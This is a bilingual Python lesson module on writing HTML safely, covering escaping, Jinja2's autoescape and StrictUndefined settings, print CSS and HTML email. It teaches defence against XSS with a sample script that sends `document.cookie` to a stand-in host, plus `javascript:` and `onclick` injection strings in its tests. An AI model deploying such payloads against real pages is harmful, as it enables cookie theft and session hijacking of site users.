// Python week 14, day 5 — Python writes HTML: escaping, Jinja2 templates, their two dangerous defaults, printing to PDF, HTML email.
// Checked 2026-12-29 with Jinja2 3.1.6 on Python 3.14 (also run in the page, through Pyodide); the print rules were measured on a PDF made by Chromium;
// the email was built and read back, not sent to a real mail program (sending is week 12).
const { B, L, P, C, W, D, Q, T, O, R } = require('../lib');
module.exports = {
  title: B('بايثون تكتب الصفحات', 'Python writes the pages'),
  goal: B('يكتب برنامجك تقارير HTML من البيانات، بقالب منفصل عن الكود، ولا يستطيع أي نص في البيانات أن يفسد الصفحة، ثم تطبعها PDF أو ترسلها بالبريد.',
    'Your program writes HTML reports from data, with a template apart from the code, where no text in the data can spoil the page; then you print them to PDF or send them by email.'),
  learn: [
    L(B('البيانات ليست كوداً', 'Data is not code'),
      B('أبسط طريقة لكتابة صفحة من بايثون هي `f"<td>{name}</td>"`. وفيها أخطر خطأ في الويب.\n\nماذا لو كان الاسم `Omar <b>`؟ يصير باقي التقرير عريضاً. وماذا لو كتب زبون في حقل الاسم:\n\n```\n<script>fetch("https://bad.example/?c=" + document.cookie)</script>\n```\n\nيصير نص كتبه غريب **كوداً يعمل في متصفح كل من يفتح التقرير**. هذا اسمه XSS، والعلاج دالة واحدة: `html.escape(text)` تحول `<` و`>` و`&` وعلامتي التنصيص إلى رموز تُعرض ولا تُنفذ.\n\nثلاث قواعد:\n\n1. **نظف عند الكتابة في الصفحة**، لا عند الحفظ في قاعدة البيانات. البيانات تبقى كما كتبها صاحبها، لأنها قد تذهب غداً إلى Excel.\n2. **نظف كل قيمة**، ولو كنت تظنها سليمة. اسم المنتج يكتبه زميلك، والمدينة تأتي من ملف.\n3. **الخصائص بين علامتي تنصيص دائماً:** `title="{escape(x)}"`. دونهما لا يحمي `escape`.\n\nوالرابط حالة خاصة: `href="javascript:..."` ليس فيه أي رمز يُنظف. فافحص أنه يبدأ بـ `https://` قبل أن تضعه.',
        'The simplest way to write a page from Python is `f"<td>{name}</td>"`. It holds the most dangerous mistake of the web.\n\nWhat if the name is `Omar <b>`? The rest of the report turns bold. And what if a customer writes in the name field:\n\n```\n<script>fetch("https://bad.example/?c=" + document.cookie)</script>\n```\n\nA text written by a stranger becomes **code that runs in the browser of everybody who opens the report**. This is called XSS, and the cure is one function: `html.escape(text)` turns `<`, `>`, `&` and both quotation marks into signs that are shown and not run.\n\nThree rules:\n\n1. **Escape when you write into the page**, not when you save to the database. Data stays as its owner wrote it, since tomorrow it may go to Excel.\n2. **Escape every value**, even one you think is safe. A colleague types the name of the product, and the city comes from a file.\n3. **Attributes always between quotation marks:** `title="{escape(x)}"`. Without them `escape` does not protect you.\n\nA link is a special case: `href="javascript:..."` has no sign to escape. So check that it starts with `https://` before you put it in.'),
      `from html import escape

customers = [("Sara Ahmed", 1200.0), ("Omar <b>Adel", 450.5), ("Hassan & Sons", 3100.0),
             ('<script>alert("hi")</script>', 1.0)]


def rows(data, clean):
    return "\\n".join(f"<tr><td>{clean(name)}</td><td>{amount:,.2f}</td></tr>" for name, amount in data)


print("WRONG")
print(rows(customers, str))
print()
print("RIGHT")
print(rows(customers, escape))
print()

name = 'A4 paper" onclick="alert(1)'
print(f'<p title="{escape(name)}">')
print(escape("javascript:alert(1)"), " ← escape changed nothing: check the start of a link")`,
      B('التنظيف مرتين. يظهر للقارئ `Hassan &amp;amp; Sons`. نظف مرة واحدة، في السطر الذي يكتب في الصفحة.', 'Escaping twice. The reader sees `Hassan &amp;amp; Sons`. Escape once, in the line that writes into the page.'),
      { run: 1 }),
    L(B('القالب: الشكل في ملف، والأرقام في آخر', 'The template: the look in one file, the numbers in another'),
      B('بعد خمسين سطراً من `f"..."` لا تعرف أين الشكل وأين الحساب. مكتبة Jinja2 تفصلهما:\n\n```\npython -m pip install jinja2\n```\n\nالقالب صفحة HTML عادية فيها ثلاثة أشياء فقط:\n\n- `{{ total }}` ضع القيمة هنا.\n- `{% for row in rows %} ... {% endfor %}` و`{% if ... %} ... {% endif %}` منطق بسيط.\n- `{# ملاحظة #}` لا تظهر في الناتج.\n\nو`row.city` تعمل مع القاموس أيضاً، فلا تحتاج إلى `row["city"]`. وبعد `|` **مرشح** يغير القيمة: `{{ names|join(", ") }}` و`{{ rows|length }}` و`{{ city|upper }}`. وتستطيع أن تضيف مرشحك: دالة بايثون عادية في `env.filters`.\n\nفي بايثون ثلاث خطوات: `Environment` بإعداداتها مرة واحدة، ثم `get_template`، ثم `render` بالبيانات.\n\nوالحساب كله يبقى في بايثون. إذا وجدت نفسك تجمع في القالب، فانقل ذلك إلى الكود، حيث تستطيع أن تختبره.\n\nاضغط زر التشغيل: الصفحة تنزّل Jinja2 وحدها.',
        'After fifty lines of `f"..."` you cannot tell the look from the sums. The Jinja2 library sets them apart:\n\n```\npython -m pip install jinja2\n```\n\nA template is an ordinary HTML page with only three things in it:\n\n- `{{ total }}`: put the value here.\n- `{% for row in rows %} ... {% endfor %}` and `{% if ... %} ... {% endif %}`: simple logic.\n- `{# a note #}`: not shown in the result.\n\n`row.city` works with a dictionary too, so there is no need for `row["city"]`. After a `|` comes a **filter** that changes the value: `{{ names|join(", ") }}`, `{{ rows|length }}`, `{{ city|upper }}`. And you can add a filter of your own: an ordinary Python function in `env.filters`.\n\nIn Python there are three steps: an `Environment` with its settings, once; then `get_template`; then `render` with the data.\n\nAll of the sums stay in Python. If you find yourself adding up in the template, move that to the code, where you can test it.\n\nPress run: the page fetches Jinja2 by itself.'),
      `from jinja2 import DictLoader, Environment, StrictUndefined

TEMPLATE = """<h1>{{ title }}</h1>
{# the table of cities #}
<table>
{% for row in rows %}
  <tr{% if row.late %} class="late"{% endif %}><td>{{ loop.index }}</td><td>{{ row.city }}</td><td>{{ row.total|money }}</td></tr>
{% else %}
  <tr><td>No sales today</td></tr>
{% endfor %}
</table>
<p>{{ rows|length }} cities</p>"""

env = Environment(
    loader=DictLoader({"report.html": TEMPLATE}),     # in a real project: FileSystemLoader("templates")
    autoescape=True,                                  # every value goes through escape
    undefined=StrictUndefined,                        # a missing value is an error
    trim_blocks=True, lstrip_blocks=True,             # no empty lines where the tags were
)
env.filters["money"] = lambda value: f"{value:,.2f}"

rows = [{"city": "Riyadh", "total": 12850.5}, {"city": "Abha & Khamis", "total": 4010.5, "late": True}]
print(env.get_template("report.html").render(title="Sales <September>", rows=[r | {"late": r.get("late", False)} for r in rows]))
print()
print(env.get_template("report.html").render(title="Today", rows=[]))`,
      B('نص من مستخدم داخل القالب نفسه: `env.from_string("Hello " + name)`. القالب كود، ومن يكتب فيه ينفذ ما يريد. البيانات تدخل من `render` فقط.', 'A text from a user inside the template itself: `env.from_string("Hello " + name)`. A template is code, and whoever writes in it runs what they like. Data goes in through `render` only.'),
      { run: 1 }),
    L(B('إعدادان خطيران في Jinja2', 'Two dangerous defaults of Jinja2'),
      B('**الأول: التنظيف مغلق في الأصل.** `Environment()` دون `autoescape` تكتب `<script>` كما هي. والمشهور في الأمثلة هو `select_autoescape()`، وهي تنظر إلى **اسم الملف**: تنظف `report.html`، ولا تنظف `report.html.j2`، وهو اسم شائع لملفات القوالب. فاكتب `autoescape=True` لكل ما ينتج HTML، ولا تعتمد على الاسم.\n\n**الثاني: القيمة الناقصة تختفي بصمت.** كتبت `{{ totl }}` بدل `{{ total }}`، فيظهر مكانها فارغاً، ويصل التقرير إلى المدير دون المجموع. مع `undefined=StrictUndefined` يقف البرنامج ويقول الاسم.\n\nوما عمله `|safe`؟ يقول «هذه القيمة HTML أصنعها أنا، فلا تنظفها». تستعمله لقطعة بنتها دالتك ونظفت ما فيها، ولا تستعمله أبداً لشيء جاء من الناس.\n\nوإذا احتاجت الصفحة إلى بيانات داخل `<script>` فاستعمل `{{ data|tojson }}`: تكتب JSON سليماً، وتحول `</script>` داخله إلى رموز لا تغلق الوسم.',
        '**The first: escaping is off to begin with.** An `Environment()` with no `autoescape` writes `<script>` as it is. What examples often show is `select_autoescape()`, which looks at **the name of the file**: it escapes in `report.html`, and not in `report.html.j2`, a common name for template files. So write `autoescape=True` for all that makes HTML, and do not lean on the name.\n\n**The second: a missing value goes away in silence.** You wrote `{{ totl }}` for `{{ total }}`, its place stays empty, and the report reaches the manager without the total. With `undefined=StrictUndefined` the program stops and says the name.\n\nAnd what does `|safe` do? It says “this value is HTML that I made, do not escape it”. You use it for a piece that your own function built and escaped, and never for something that came from people.\n\nIf the page needs data inside a `<script>`, use `{{ data|tojson }}`: it writes sound JSON, and turns a `</script>` in it into signs that do not close the tag.'),
      `from jinja2 import DictLoader, Environment, StrictUndefined, UndefinedError, select_autoescape

files = DictLoader({"page.html": "<p>{{ name }}</p>", "page.html.j2": "<p>{{ name }}</p>", "sum.html": "Total: {{ totl }}."})
name = "<b>Omar"

show = lambda label, env, file: print(f"{label:<34}{env.get_template(file).render(name=name, total=5)}")
show("no setting", Environment(loader=files), "page.html")
show("select_autoescape, .html", Environment(loader=files, autoescape=select_autoescape()), "page.html")
show("select_autoescape, .html.j2", Environment(loader=files, autoescape=select_autoescape()), "page.html.j2")
show("autoescape=True, .html.j2", Environment(loader=files, autoescape=True), "page.html.j2")
print()

show("a wrong name, no setting", Environment(loader=files), "sum.html")
try:
    show("", Environment(loader=files, undefined=StrictUndefined), "sum.html")
except UndefinedError as e:
    print(f"{'a wrong name, StrictUndefined':<34}{type(e).__name__}: {e}")
print()

env = Environment(autoescape=True)
print(env.from_string("<script>const data = {{ data|tojson }};</script>").render(data={"note": "</script><b>"}))`,
      B('نسخ `Environment(loader=...)` من مثال قديم دون السطرين. التقرير يعمل أشهراً، حتى يأتي اسم فيه `<`.', 'Copying an `Environment(loader=...)` from an old example without the two lines. The report works for months, until a name comes with a `<` in it.'),
      { run: 1 }),
    L(B('الطباعة وملف PDF', 'Printing and PDF'),
      B('صفحة HTML تصير PDF من المتصفح: Ctrl+P ثم «حفظ كـ PDF». وفي الأسبوع 16 يفعلها برنامجك وحده. لكن الشاشة ليست ورقة، فأضف قسماً للطباعة:\n\n- `@page { size: A4; margin: 15mm; }` حجم الورقة وهوامشها.\n- `@media print { nav, button { display: none; } }` ما لا معنى له على الورق.\n- `tr, .card { break-inside: avoid; }` لا ينقسم الصف بين صفحتين.\n- `h2 { break-after: avoid; }` العنوان لا يبقى وحده آخر الصفحة.\n- `.page-break { break-before: page; }` قسم يبدأ في صفحة جديدة.\n\nوشيئان يفاجئانك:\n\n1. **الخلفيات الملونة لا تُطبع** ما لم يختر المستخدم ذلك. فأشرطة أمس تختفي. السطر `print-color-adjust: exact` على العنصر يطبعها.\n2. **`<thead>` يتكرر وحده** أعلى كل صفحة. وهذا سبب آخر لكتابة الجدول السليم في اليوم الثاني.\n\nفي F12 اضغط Ctrl+Shift+P واكتب `print`، واختر محاكاة الطباعة، فترى الشكل دون أن تطبع.',
        'An HTML page becomes a PDF from the browser: Ctrl+P, then “Save as PDF”. In week 16 your program does it alone. But a screen is not a sheet of paper, so add a part for printing:\n\n- `@page { size: A4; margin: 15mm; }`: the size of the paper and its margins.\n- `@media print { nav, button { display: none; } }`: what makes no sense on paper.\n- `tr, .card { break-inside: avoid; }`: a row is not split over two pages.\n- `h2 { break-after: avoid; }`: a heading does not stay alone at the end of a page.\n- `.page-break { break-before: page; }`: a part that starts on a new page.\n\nAnd two things that surprise you:\n\n1. **Coloured backgrounds are not printed** unless the user chooses so. The bars of yesterday are gone. The line `print-color-adjust: exact` on the element prints them.\n2. **A `<thead>` repeats by itself** at the top of each page. One more reason to write the sound table of day 2.\n\nIn F12 press Ctrl+Shift+P, type `print`, and choose to emulate print: you see the look without printing.'),
      `<style>
  body { font-family: system-ui, sans-serif; color: #26302b; margin: 1rem; }
  nav { background: #26302b; color: #fff; padding: 0.5rem 1rem; }
  .bar { block-size: 1rem; inline-size: 60%; background: #2f6f4e; print-color-adjust: exact; }
  table { border-collapse: collapse; width: 100%; }
  th, td { text-align: start; padding: 0.4rem; border-bottom: 1px solid #d5ddd8; }
  .on-paper { display: none; }

  @page { size: A4; margin: 15mm; }
  @media print {
    nav, button { display: none; }
    .on-paper { display: block; }
    body { margin: 0; font-size: 11pt; }
    tr { break-inside: avoid; }
    h2 { break-after: avoid; }
  }
</style>
<nav>Reports</nav>
<h2>September</h2>
<div class="bar"></div>
<table>
  <thead><tr><th>City</th><th>Revenue</th></tr></thead>
  <tbody><tr><td>Riyadh</td><td>12,850.50</td></tr><tr><td>Jeddah</td><td>7,730.00</td></tr></tbody>
</table>
<p class="on-paper">Printed from the reports program. Internal use only.</p>
<button type="button" onclick="document.querySelector('.on-paper').style.display = 'block'">Show the line for paper</button>`,
      B('تصميم التقرير على الشاشة فقط، ثم اكتشاف يوم الاجتماع أن الأعمدة خرجت عن الورقة. اطبعه PDF مرة قبل أن تسلمه.', 'Designing the report on the screen only, and finding on the day of the meeting that the columns ran off the paper. Print it to PDF once before you hand it over.'),
      { run: 'html' }),
    L(B('صفحة داخل رسالة بريد', 'A page inside an email'),
      B('في الأسبوع 12 أرسلت رسالة فيها نص و HTML. وبرامج البريد أقدم من المتصفحات في فهم CSS، وكل واحد منها يتجاهل أشياء مختلفة. فالقواعد هنا عكس ما تعلمته أمس:\n\n- التنسيق على العنصر نفسه: `style="..."`. بعض البرامج تحذف `<style>` كله.\n- الترتيب بجدول، لا flex ولا grid. وضع عليه `role="presentation"`، فيعرف قارئ الشاشة أنه ليس جدول بيانات.\n- عرض 600 بكسل تقريباً، وخط معروف مثل Arial.\n- لا JavaScript، ولا نماذج، ولا ملف CSS خارجي.\n- الصور قد تُحجب حتى يسمح القارئ، فلا تضع رقماً مهماً داخل صورة.\n- **نسخة نصية دائماً** بجانب HTML.\n\nوالمفيد: صف سطراً أو سطرين فيهما الرقم والتغير، ثم رابط أو مرفق للتقرير الكامل. لا أحد يقرأ لوحة كاملة في الهاتف داخل رسالة.\n\nجربها بإرسالها إلى نفسك، وافتحها على الهاتف وعلى الحاسوب، قبل أن ترسلها إلى غيرك.',
        'In week 12 you sent a message with a text and an HTML part. Mail programs are older than browsers in their understanding of CSS, and each ignores different things. So the rules here are the opposite of yesterday’s:\n\n- Styles on the element itself: `style="..."`. Some programs drop the whole `<style>`.\n- Layout with a table, no flex and no grid. Put `role="presentation"` on it, and a screen reader knows that it is not a table of data.\n- A width of about 600 pixels, and a well-known font such as Arial.\n- No JavaScript, no forms, and no CSS file outside.\n- Images may be blocked until the reader allows them, so do not put a number that matters inside an image.\n- **Always a text version** next to the HTML.\n\nWhat is useful: a line or two with the number and the change, and then a link or an attachment with the full report. Nobody reads a whole dashboard on a phone inside a message.\n\nTry it by sending it to yourself, and open it on a phone and on a computer, before you send it to others.'),
      `from email.message import EmailMessage
from html import escape


def summary_mail(day, total, change, rows, link):
    cell = "padding:8px 12px;border-bottom:1px solid #d5ddd8;"
    lines = "".join(f'<tr><td style="{cell}">{escape(city)}</td>'
                    f'<td align="right" style="{cell}">{value:,.2f}</td></tr>' for city, value in rows)
    page = f"""<html lang="en"><body style="margin:0;font-family:Arial,sans-serif;color:#26302b">
<table role="presentation" width="600" align="center" cellpadding="0" cellspacing="0"><tr><td style="padding:16px">
  <p style="font-size:24px;font-weight:bold;margin:0">{total:,.2f} SAR</p>
  <p style="margin:0 0 16px">{escape(day)}, {change:+.1%} on the day before</p>
  <table width="100%" cellpadding="0" cellspacing="0">{lines}</table>
  <p><a href="{escape(link)}" style="color:#2f6f4e">Open the full report</a></p>
</td></tr></table></body></html>"""
    message = EmailMessage()
    message["Subject"] = f"Sales {day}: {total:,.0f} SAR ({change:+.0%})"
    message.set_content("\\n".join([f"{total:,.2f} SAR, {change:+.1%} on the day before", ""]
                                  + [f"{city}: {value:,.2f}" for city, value in rows] + ["", link]))
    message.add_alternative(page, subtype="html")
    return message


mail = summary_mail("2026-09-30", 24591.0, 0.124, [("Riyadh", 12850.5), ("Abha & Khamis", 4010.5)],
                    "https://example.com/r?d=30&m=9")
print(mail["Subject"])
print([part.get_content_type() for part in mail.walk()])
print(mail.get_body(("plain",)).get_content())
print("&amp;m=9" in mail.get_body(("html",)).get_content(), "← the & of the link was escaped")`,
      B('إرسال صفحة اللوحة كما هي بالبريد. تظهر عند بعضهم كومة نصوص بلا ترتيب، لأن grid و `<style>` ذهبا.', 'Sending the dashboard page by email as it is. For some it shows as a heap of text in no order, as the grid and the `<style>` are gone.'),
      { run: 1 })
  ],
  practice: [
    P('احفظ ناتج `rows(customers, str)` في صفحة وافتحها، ثم ناتج `rows(customers, escape)`.', 'Save the output of `rows(customers, str)` in a page and open it, and then that of `rows(customers, escape)`.',
      'في الأولى تظهر نافذة `hi`، ويصير ما بعد عمر عريضاً. وفي الثانية ترى النص كما كُتب.', 'In the first, a window says `hi`, and what comes after Omar is bold. In the second you see the text as it was written.'),
    P('انقل القالب من الدرس الثاني إلى `templates/report.html`، واستعمل `FileSystemLoader("templates")`.', 'Move the template of lesson 2 to `templates/report.html`, and use `FileSystemLoader("templates")`.',
      'الناتج نفسه، والقالب يُلون في المحرر لأنه ملف HTML.', 'The same output, and your editor colours the template, as it is an HTML file.'),
    P('اكتب في القالب `{{ row.totl }}`، وشغّل، ثم احذف `StrictUndefined` وشغّل.', 'Write `{{ row.totl }}` in the template and run, then remove the `StrictUndefined` and run.',
      'أولاً `UndefinedError` فيه الاسم `totl`. ثم خطأ من المرشح `money`، أو خانة فارغة إذا لم يكن هناك مرشح.', 'First an `UndefinedError` with the name `totl`. Then an error from the filter `money`, or an empty cell where there is no filter.'),
    P('ضع جدولاً فيه 120 صفاً في صفحة، واطبعها PDF من المتصفح.', 'Put a table of 120 rows in a page, and print it to PDF from the browser.',
      'عدة صفحات، وصف العناوين يتكرر أعلى كل واحدة إذا كان داخل `<thead>`.', 'Several pages, with the row of headings repeated at the top of each if it is in a `<thead>`.'),
    P('اطبع صفحة الأشرطة من أمس مرة كما هي، ومرة بعد إضافة `print-color-adjust: exact` إلى `.bar`.', 'Print yesterday’s page of bars once as it is, and once after adding `print-color-adjust: exact` to `.bar`.',
      'الأشرطة غائبة في الأولى وظاهرة في الثانية، ما لم يكن خيار طباعة الخلفيات مفعلاً عندك.', 'The bars are missing the first time and there the second, unless printing backgrounds is switched on for you.'),
    P('أرسل رسالة `summary_mail` إلى نفسك بدالة الأسبوع 12، وافتحها على الهاتف.', 'Send the message of `summary_mail` to yourself with the function of week 12, and open it on your phone.',
      'الرقم الكبير أولاً، ثم جدول المدن، ثم الرابط. وإذا اختلف الشكل بين برنامجين، فاختر ما يعمل فيهما.', 'The big number first, then the table of cities, then the link. If the look differs between two programs, choose what works in both.')
  ],
  drills: [
    D(B('اكتب `cell(value)`: تعيد `<td>` لقيمة واحدة. العدد (`int` أو `float`) داخل `<td class="num">` بفواصل الآلاف، ومع `float` خانتان عشريتان. و`None` تصير `<td>–</td>`. وغير ذلك نص منظف. و`True` و`False` تصيران `yes` و`no`.', 'Write `cell(value)`: it returns the `<td>` of one value. A number (`int` or `float`) goes in a `<td class="num">` with thousands commas, and a `float` with two decimals. `None` becomes `<td>–</td>`. Anything else is escaped text. `True` and `False` become `yes` and `no`.'),
      'def cell(value):\n    return f"<td>{value}</td>"\n',
      { test: 'for v, want in [("R&D <x>", "<td>R&amp;D &lt;x&gt;</td>"), (1250, \'<td class="num">1,250</td>\'), (1250.5, \'<td class="num">1,250.50</td>\'), (None, "<td>–</td>"), (True, "<td>yes</td>"), (False, "<td>no</td>"), (0, \'<td class="num">0</td>\'), (-3.0, \'<td class="num">-3.00</td>\')]:\n    got = cell(v)\n    assert got == want, f"{v!r}: got {got}"' },
      [B('`True` من نوع `int` أيضاً، فافحص `bool` أولاً.', '`True` is an `int` too, so check for `bool` first.'), B('`f"{value:,.2f}"` للـ `float`، و`f"{value:,}"` للـ `int`.', '`f"{value:,.2f}"` for a `float`, and `f"{value:,}"` for an `int`.')],
      'from html import escape\n\ndef cell(value):\n    if value is None:\n        return "<td>–</td>"\n    if isinstance(value, bool):\n        return f"<td>{\'yes\' if value else \'no\'}</td>"\n    if isinstance(value, float):\n        return f\'<td class="num">{value:,.2f}</td>\'\n    if isinstance(value, int):\n        return f\'<td class="num">{value:,}</td>\'\n    return f"<td>{escape(str(value))}</td>"\n'),
    D(B('اكتب `link(url, text)`: تعيد `<a href="...">...</a>` بقيمتين منظفتين، إذا كان الرابط يبدأ بـ `http://` أو `https://` أو `mailto:` (مهما كانت حالة الحروف، وبعد حذف المسافات حوله). وغير ذلك تعيد النص المنظف وحده.', 'Write `link(url, text)`: it returns `<a href="...">...</a>` with both values escaped, if the URL starts with `http://`, `https://` or `mailto:` (in any case of letters, after removing the spaces around it). Otherwise it returns only the escaped text.'),
      'def link(url, text):\n    return f\'<a href="{url}">{text}</a>\'\n',
      { test: 'assert link("https://a.co/?x=1&y=2", "A & B") == \'<a href="https://a.co/?x=1&amp;y=2">A &amp; B</a>\'\nassert link(" HTTPS://a.co ", "x") == \'<a href="HTTPS://a.co">x</a>\'\nassert link("mailto:a@b.co", "mail") == \'<a href="mailto:a@b.co">mail</a>\'\nfor bad in ("javascript:alert(1)", " JavaScript:alert(1)", "data:text/html,x", "", "httpsx://a"):\n    assert link(bad, "<b>") == "&lt;b&gt;", bad\nassert link(\'https://a.co/" onclick="x\', "t") == \'<a href="https://a.co/&quot; onclick=&quot;x">t</a>\'' },
      [B('اسمح بما تعرفه، ولا تحاول أن تمنع كل سيئ.', 'Allow what you know, and do not try to forbid all that is bad.'), B('`url.strip().lower().startswith(("http://", "https://", "mailto:"))`', '`url.strip().lower().startswith(("http://", "https://", "mailto:"))`')],
      'from html import escape\n\ndef link(url, text):\n    url = url.strip()\n    if not url.lower().startswith(("http://", "https://", "mailto:")):\n        return escape(text)\n    return f\'<a href="{escape(url)}">{escape(text)}</a>\'\n'),
    D(B('اكتب `render(template, **data)`: تستبدل كل `{{ name }}` (بمسافات أو دونها) بالقيمة منظفة. و`{{ name|safe }}` بالقيمة كما هي. والاسم الناقص يرفع `KeyError`. لا تستعمل Jinja2.', 'Write `render(template, **data)`: it replaces each `{{ name }}` (with or without the spaces) with the escaped value, and `{{ name|safe }}` with the value as it is. A missing name raises a `KeyError`. Do not use Jinja2.'),
      'def render(template, **data):\n    for name, value in data.items():\n        template = template.replace("{{ " + name + " }}", str(value))\n    return template\n',
      { test: 'assert render("<p>{{ a }} {{b}}</p>", a="<x>", b=5) == "<p>&lt;x&gt; 5</p>"\nassert render("{{ t|safe }}|{{ t }}", t="<b>") == "<b>|&lt;b&gt;"\nassert render("{{ a }}", a="{{ b }}", b="no") == "{{ b }}", "a value must not be read as a template"\ntry:\n    render("{{ totl }}", total=1)\n    raise AssertionError("a missing name must raise KeyError")\nexcept KeyError as e:\n    assert "totl" in str(e)\nassert render("no names") == "no names"' },
      [B('`re.sub` مع دالة تمر على القالب مرة واحدة، فلا تُقرأ القيم قوالب.', 'A `re.sub` with a function goes over the template once, so the values are not read as templates.'), B('`r"\\{\\{\\s*(\\w+)(\\|safe)?\\s*\\}\\}"`', '`r"\\{\\{\\s*(\\w+)(\\|safe)?\\s*\\}\\}"`')],
      'import re\nfrom html import escape\n\ndef render(template, **data):\n    def put(m):\n        value = str(data[m[1]])\n        return value if m[2] else escape(value)\n    return re.sub(r"\\{\\{\\s*(\\w+)(\\|safe)?\\s*\\}\\}", put, template)\n'),
    D(B('اكتب `highlight(text, term)`: تعيد النص منظفاً، وكل ظهور للكلمة `term` (مهما كانت حالة الحروف) داخل `<mark>`، بحروفها كما كُتبت. الكلمة نص عادي وليست regex. وإذا كانت فارغة فالنص المنظف وحده.', 'Write `highlight(text, term)`: it returns the text escaped, with each `term` in it (in any case of letters) inside a `<mark>`, in the letters it was written with. The term is plain text, not a regex. If it is empty, only the escaped text.'),
      'def highlight(text, term):\n    return text.replace(term, f"<mark>{term}</mark>")\n',
      { test: 'assert highlight("Pen and PENCIL", "pen") == "<mark>Pen</mark> and <mark>PEN</mark>CIL"\nassert highlight("a <b> & c", "b") == "a &lt;<mark>b</mark>&gt; &amp; c"\nassert highlight("R&D and amp", "amp") == "R&amp;D and <mark>amp</mark>", highlight("R&D and amp", "amp")\nassert highlight("3.5 or 345", "3.5") == "<mark>3.5</mark> or 345"\nassert highlight("x < y", "") == "x &lt; y"\nassert highlight("a&b", "a&b") == "<mark>a&amp;b</mark>"' },
      [B('إذا نظفت أولاً ثم بحثت، فستجد `amp` داخل `&amp;`. قسّم النص الأصلي ثم نظف كل قطعة.', 'If you escape first and then search, you find `amp` inside `&amp;`. Split the original text, and then escape each piece.'), B('`re.split(f"({re.escape(term)})", text, flags=re.I)` تعيد القطع، والمطابق في الأماكن الفردية.', '`re.split(f"({re.escape(term)})", text, flags=re.I)` returns the pieces, with the matches in the odd places.')],
      'import re\nfrom html import escape\n\ndef highlight(text, term):\n    if not term:\n        return escape(text)\n    pieces = re.split(f"({re.escape(term)})", text, flags=re.I)\n    return "".join(f"<mark>{escape(p)}</mark>" if i % 2 else escape(p) for i, p in enumerate(pieces))\n'),
    D(B('اكتب `inline(page, styles)`: للبريد. `styles` قاموس `{"td": "padding:8px"}`. أضف `style="..."` إلى كل وسم فتح اسمه في القاموس. وإذا كان للوسم `style` من قبل فلا تغيره. و`"t"` لا تصيب `<td>`.', 'Write `inline(page, styles)`, for email. `styles` is a dictionary `{"td": "padding:8px"}`. Add a `style="..."` to each opening tag whose name is in the dictionary. If the tag has a `style` already, leave it. `"t"` does not match `<td>`.'),
      'def inline(page, styles):\n    for tag, style in styles.items():\n        page = page.replace("<" + tag, f\'<{tag} style="{style}"\')\n    return page\n',
      { test: 's = {"td": "padding:8px", "p": "margin:0"}\nassert inline("<p>a</p><td>1</td>", s) == \'<p style="margin:0">a</p><td style="padding:8px">1</td>\'\nassert inline(\'<td align="right">1</td>\', s) == \'<td style="padding:8px" align="right">1</td>\'\nassert inline(\'<td style="x:1">1</td>\', s) == \'<td style="x:1">1</td>\'\nassert inline("<pre>a</pre><tbody>", {"p": "a", "t": "b"}) == "<pre>a</pre><tbody>"' },
      [B('`re.sub(r"<([a-z][a-z0-9]*)([^>]*)>", ...)` تمسك الاسم كاملاً.', '`re.sub(r"<([a-z][a-z0-9]*)([^>]*)>", ...)` catches the whole name.'), B('في الدالة: إذا لم يوجد الاسم، أو كانت `style=` في الباقي، فأعد `m[0]`.', 'In the function: if the name is not there, or the rest has a `style=`, return `m[0]`.')],
      'import re\n\ndef inline(page, styles):\n    def add(m):\n        tag, rest = m[1], m[2]\n        if tag not in styles or re.search(r"\\bstyle\\s*=", rest):\n            return m[0]\n        return f\'<{tag} style="{styles[tag]}"{rest}>\'\n    return re.sub(r"<([a-z][a-z0-9]*)([^>]*)>", add, page)\n')
  ],
  code: [
    C(B('بيئة قوالب جاهزة لكل مشاريعك', 'A template environment ready for all your projects'), `from datetime import date

from jinja2 import DictLoader, Environment, StrictUndefined


def make_env(loader):
    env = Environment(loader=loader, autoescape=True, undefined=StrictUndefined, trim_blocks=True, lstrip_blocks=True)
    env.filters["money"] = lambda value: f"{value:,.2f}"
    env.filters["percent"] = lambda value: f"{value:+.1%}"
    env.filters["day"] = lambda value: f"{value.day} {value:%B %Y}"
    return env


# one frame for all pages; each page fills only its own part
files = {
    "base.html": """<!doctype html>
<html lang="{{ lang|default('en') }}">
<head><meta charset="utf-8"><title>{% block title %}Report{% endblock %}</title></head>
<body>
<main>
{% block content %}{% endblock %}
</main>
<footer>{{ made|day }}</footer>
</body>
</html>""",
    "sales.html": """{% extends "base.html" %}
{% block title %}Sales{% endblock %}
{% block content %}
<p>{{ total|money }} SAR, {{ change|percent }}</p>
{% endblock %}
""",
}

env = make_env(DictLoader(files))          # with files on disk: make_env(FileSystemLoader("templates"))
print(env.get_template("sales.html").render(total=24591.0, change=-0.034, made=date(2026, 9, 30)))`),
    C(B('اكتب الصفحة دون أن تترك نصفها', 'Write a page without leaving half of it'), `import os
from pathlib import Path


def write_page(path, text):
    """The old page stays until the new one is complete; whoever has it open never sees a half."""
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    draft = path.with_name(path.name + ".tmp")
    draft.write_text(text, encoding="utf-8", newline="\\n")
    os.replace(draft, path)
    return path


page = write_page("out/report.html", "<!doctype html>\\n<title>Report</title>\\n<p>24,591.00 SAR</p>\\n")
print(page.as_posix(), page.stat().st_size, "bytes")
print(sorted(p.name for p in page.parent.iterdir()))`)
  ],
  words: [
    W('escape', 'يحول رموز HTML إلى نص يُعرض ولا يُنفذ', 'to turn the signs of HTML into text that is shown and not run', 'Escape every value in the page.'),
    W('XSS', 'كود يدخل صفحتك من نص كتبه غيرك', 'code that gets into your page from a text written by somebody else', 'A name with a <script> in it is an XSS attack.'),
    W('template engine', 'مكتبة تملأ قالباً بالبيانات', 'a library that fills a template with data', 'Jinja2 is a template engine.'),
    W('autoescape', 'تنظيف كل قيمة تلقائياً في القالب', 'escaping each value in a template without being asked', 'Environment(autoescape=True)'),
    W('filter', 'دالة تغير القيمة داخل القالب', 'a function that changes a value inside a template', '{{ total|money }}'),
    W('inline style', 'تنسيق مكتوب على العنصر نفسه', 'a style written on the element itself', '<td style="padding:8px">'),
    W('print stylesheet', 'قواعد تعمل عند الطباعة فقط', 'rules that work only when printing', '@media print { nav { display: none; } }')
  ],
  read: [
    R('Jinja: Template Designer Documentation', 'https://jinja.palletsprojects.com/en/stable/templates/', 'المتغيرات والمرشحات والوراثة، وكل المرشحات الجاهزة.', 'Variables, filters and inheritance, and all of the ready filters.'),
    R('OWASP: Cross Site Scripting Prevention', 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html', 'لماذا يختلف التنظيف بين النص والخاصية والرابط.', 'Why escaping differs between text, an attribute and a URL.')
  ],
